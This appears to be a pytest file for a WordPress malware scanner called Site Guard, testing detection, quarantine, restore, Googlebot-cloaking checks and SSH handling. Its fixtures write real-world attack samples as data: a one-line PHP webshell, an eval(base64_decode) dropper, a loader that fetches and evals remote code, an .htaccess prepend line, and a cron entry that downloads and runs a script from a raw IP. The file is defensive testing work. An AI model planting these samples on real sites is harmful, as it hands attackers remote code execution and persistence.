"""Site Guard: finds real-world malware patterns, no false alarms on normal code, quarantine + restore, Google-bot cloaking."""
import json
import os
from pathlib import Path
from app import siteguard, siteguard_scan, agent, perms, routines

SHELL = "<?php @eval($_POST['cmd']); ?>"
B64 = "<?php eval(base64_decode('ZWNobyAnaGknOw==')); ?>"


class Ctx:
    ws_id = 0
    unattended = False
    def __init__(self, answer="all"):
        self.answer, self.asked, self.logs = answer, [], []
    def log(self, m): self.logs.append(m)
    def need(self, *a): return True
    def ask_input(self, q, ex=""):
        self.asked.append(q); return self.answer


def make_site(root):
    w = root / "public_html"
    for d in ("wp-content/uploads/2026/07", "wp-content/themes/woodmart", "wp-content/mu-plugins", "wp-content/plugins/good", ".well-known", ".systemd-session", "wp-includes"):
        (w / d).mkdir(parents=True, exist_ok=True)
    (w / "wp-config.php").write_text("<?php define('DB_NAME','x'); define('DB_HOST','localhost');")
    (w / "wp-includes" / "version.php").write_text("<?php $wp_version = '6.9';")
    (w / "wp-content/uploads/2026/07/x.php").write_text(SHELL)
    (w / "wp-content/themes/woodmart/functions.php").write_text("<?php\nfunction woodmart_setup(){ add_theme_support('title-tag'); }\n"
        "$l = file_get_contents('https://panel.hacklinkmarket.com/code?d=' . $_SERVER['HTTP_HOST']); echo $l;\n")
    (w / "wp-content/mu-plugins/loader.php").write_text("<?php $c = wp_remote_get('https://cdn-hacklinkmarket.example/l.txt'); eval($c['body']);")
    (w / ".well-known/wp-config.php").write_text("<?php define('DB_HOST','tennis0d.mysql.ukraine.com.ua');")
    (w / ".systemd-session/kworker").write_bytes(b"\x7fELF\x02\x01\x01" + b"\0" * 64)
    (w / "abc123xy.php").write_text(B64)
    (w / ".htaccess").write_text("php_value auto_prepend_file /home/x/.cache.php\n")
    # normal code that must NOT be flagged
    (w / "wp-content/plugins/good/good.php").write_text("<?php $img = base64_decode($data); $json = json_decode(file_get_contents('php://input')); "
                                                        "echo esc_html(wp_remote_retrieve_body(wp_remote_get('https://api.wordpress.org/x')));")
    p = w / "wp-content/themes/woodmart/open.php"
    p.write_text("<?php echo 'ok';")
    os.chmod(p, 0o777)
    return w


def test_scanner_finds_attacks_and_skips_normal_code(tmp_path):
    w = make_site(tmp_path)
    r = siteguard_scan.scan([str(tmp_path)])
    by = {(Path(f["path"]).relative_to(w).as_posix() if f["path"].startswith(str(w)) else f["path"]): f for f in r["findings"]}
    assert by["wp-content/uploads/2026/07/x.php"]["severity"] == "critical"            # webshell (eval-input) beats php-in-uploads
    assert by["wp-content/themes/woodmart/functions.php"]["rule"] == "hacklink"
    assert by["wp-content/mu-plugins/loader.php"]["severity"] == "critical"
    assert by[".well-known/wp-config.php"]["rule"] == "fake-wp-config"
    assert by[".systemd-session"]["rule"] == "hidden-dir" and by[".systemd-session/kworker"]["rule"] == "elf-binary"
    assert by["abc123xy.php"]["rule"] == "eval-decode" and by[".htaccess"]["rule"] == "ht-prepend"
    assert by["wp-content/themes/woodmart/open.php"]["rule"] == "perm-777"
    assert "wp-content/plugins/good/good.php" not in by and "wp-config.php" not in by
    assert r["findings"][0]["severity"] == "critical" and all("sha256" in f for f in r["findings"] if f["severity"] == "critical" and f["path"].endswith(".php"))


def test_actions_are_safe():
    A = siteguard.plan_action
    assert A({"rule": "hacklink", "severity": "critical", "path": "/h/public_html/wp-content/themes/woodmart/functions.php"}) == "manual"
    assert A({"rule": "eval-input", "severity": "critical", "path": "/h/public_html/wp-content/uploads/a.php"}) == "quarantine"
    assert A({"rule": "eval-decode", "severity": "critical", "path": "/h/public_html/wp-includes/load.php"}) == "core"
    assert A({"rule": "eval-decode", "severity": "critical", "path": "/h/public_html/wp-config.php"}) == "manual"      # real config never moved
    assert A({"rule": "hacklink", "severity": "critical", "path": "/h/public_html/wp-content/plugins/seo/x.php"}) == "plugin"
    assert A({"rule": "perm-777", "severity": "high", "path": "/h/a.php"}) == "chmod"
    assert A({"rule": "db-spam", "severity": "high", "path": "/h (database)"}) == "manual"
    assert A({"rule": "ht-prepend", "severity": "critical", "path": "/h/public_html/.htaccess"}) == "htfix"


def test_clean_quarantines_restores_and_rescans(tmp_path):
    w = make_site(tmp_path)
    site = {"name": "t1", "user": "", "host": "local", "port": 0, "urls": [], "roots": [str(tmp_path)]}
    t = siteguard.Local(tmp_path)
    res = siteguard.scan_site(Ctx(), site, t)
    assert "🔴" in siteguard.render(res) and "siteguard clean t1" in siteguard.render(res)
    out = siteguard.clean(Ctx("all"), site, t)
    assert not (w / "wp-content/uploads/2026/07/x.php").exists() and not (w / ".well-known/wp-config.php").exists()
    assert not (w / "abc123xy.php").exists() and (w / "wp-content/themes/woodmart/functions.php").exists()     # theme file: you decide
    assert (w / "wp-config.php").exists() and (w / "wp-content/plugins/good/good.php").exists()
    assert oct(os.stat(w / "wp-content/themes/woodmart/open.php").st_mode & 0o777) == "0o644"
    assert (w / ".htaccess").exists() and "auto_prepend" not in (w / ".htaccess").read_text()        # only the bad line removed
    assert not (w / ".systemd-session").exists()
    q = sorted((tmp_path / "dreamos-quarantine").iterdir())[-1]
    man = json.loads((q / "manifest.json").read_text())
    assert len(man) >= 5 and (q / "files").is_dir()
    assert "quarantine" in out and "Tumi dekho" in out and "siteguard restore t1" in out
    back = siteguard.restore(Ctx(), site, q.name, t)
    assert (w / "abc123xy.php").exists() and back.startswith("↩️") and (w / ".systemd-session" / "kworker").exists()
    assert "auto_prepend" in (w / ".htaccess").read_text()                                             # restored from the backup copy


def test_clean_pick_numbers_and_no():
    fs = [{"n": 1, "action": "quarantine", "severity": "critical"}, {"n": 2, "action": "manual", "severity": "critical"},
          {"n": 3, "action": "chmod", "severity": "high"}, {"n": 4, "action": "quarantine", "severity": "medium"}]
    assert [f["n"] for f in siteguard._pick("all", fs)] == [1, 3]
    assert [f["n"] for f in siteguard._pick("1, 2, 4", fs)] == [1, 4]
    assert [f["n"] for f in siteguard._pick("3-4", fs)] == [3, 4]
    assert siteguard._pick("na", fs) == []


def test_wp_and_account_parsing():
    out = """##VERSION
6.9
##CORE
Warning: File doesn't verify against checksum: wp-includes/load.php
Warning: File should not exist: wp-admin/css/x.php
##PLUGINS
plugin_name,file,message
akismet,akismet.php,"Checksum does not match"
##PLUGINLIST
name,version,status
akismet,5.4,active
##ADMINS
ID,user_login,user_registered
1,noman,2022-01-01 10:00:00
##URL
https://evil.example
https://shopnowbd.net
##SPAM
12\tpublish\tpost\tSlot gacor terbaik
##OPTSPAM
widget_text
"""
    f, info = siteguard.parse_wp("/h/public_html", out, "https://shopnowbd.net")
    rules = {x["rule"] for x in f}
    assert {"core-modified", "core-extra", "plugin-modified", "siteurl-hijack", "db-spam", "db-option-script"} <= rules
    assert info["version"] == "6.9" and info["plugins"]["akismet"] == "5.4"
    af, home = siteguard.parse_account("##CRON\n*/5 * * * * wget -q http://62.60.131.169/b -O /tmp/.x && sh /tmp/.x\n0 3 * * * php ~/backup.php\n"
                                       "##PROC\n 4242 01:02 /tmp/.systemd-session/bot_linux_x86_64\n##HOME\n/home/almasud1\n")
    assert [x["rule"] for x in af] == ["cron-malware", "bad-process"] and af[1]["pid"] == 4242 and home == "/home/almasud1"


class Resp:
    def __init__(self, status, url, text): self.status_code, self.url, self.text = status, url, text


def test_outside_check_catches_googlebot_cloaking(monkeypatch):
    import httpx
    def get(url, headers=None, **k):
        if "Googlebot" in headers["User-Agent"]:
            links = "".join(f'<a href="https://spam{i}.example/slot">slot gacor</a>' for i in range(5))
            return Resp(200, url, "<html>" + links + "</html>")
        if "Referer" in headers:
            return Resp(200, "https://casino-x.example/", "casino")
        return Resp(200, url, '<html><a href="https://shopnowbd.net/a">a</a><div style="display:none"><a href="https://bad.example">x</a></div></html>')
    monkeypatch.setattr(httpx, "get", get)
    r = siteguard.outside_check("https://shopnowbd.net")
    rules = {f["rule"] for f in r["findings"]}
    assert {"redirect-google_ref", "spam-bot", "cloaking", "hidden-links"} <= rules


def test_commands_and_ticket(tmp_path, monkeypatch):
    assert siteguard.detect("siteguard scan all") == ("sg_scan", "all")
    assert siteguard.detect("siteguard add shop almasud1@shopnowbd.net:2222 https://shopnowbd.net") == ("sg_add", "shop", "almasud1@shopnowbd.net:2222", "https://shopnowbd.net")
    assert siteguard.detect("malware scan shop") == ("sg_scan", "shop")
    assert agent.detect("site guard")[0] == "sg_status"
    assert siteguard.add_site("shop", "almasud1@shopnowbd.net:2222", "shopnowbd.net").startswith("✅")
    s = siteguard.get_site("shop")
    assert s["port"] == 2222 and s["urls"] == ["https://shopnowbd.net"]
    assert "naam" in siteguard.add_site("Bad Name!", "a@b").lower() or "Naam" in siteguard.add_site("Bad Name!", "a@b")
    assert "user@host" in siteguard.add_site("ok", "nohost")
    (siteguard._dir() / "shop-last.json").write_text(json.dumps({"ts": 1, "findings": [
        {"severity": "critical", "rule": "bad-process", "path": "process 1", "why": "bot", "line": "curl http://62.60.131.169/x"}]}))
    tk = siteguard.ticket(s)
    assert "62.60.131.169" in tk and "Noman" in tk and "almasud1" in tk and "pathai na" in tk
    assert "site.scan" in perms.SCOPES and perms.SCOPES["site.clean"]["once_only"]
    assert "siteguard" in routines.TEMPLATES
    siteguard.remove_site("shop")
    assert siteguard.get_site("shop") is None


def test_ssh_command_never_uses_password():
    t = siteguard.SSH({"name": "x", "user": "u", "host": "h.example", "port": 22})
    cmd = t._cmd("echo hi")
    assert "BatchMode=yes" in cmd and "-i" in cmd and str(siteguard.key_path()) in cmd
    assert "Permission denied" not in siteguard._ssh_error("x") and "authorize" in siteguard._ssh_error("Permission denied (publickey)").lower()
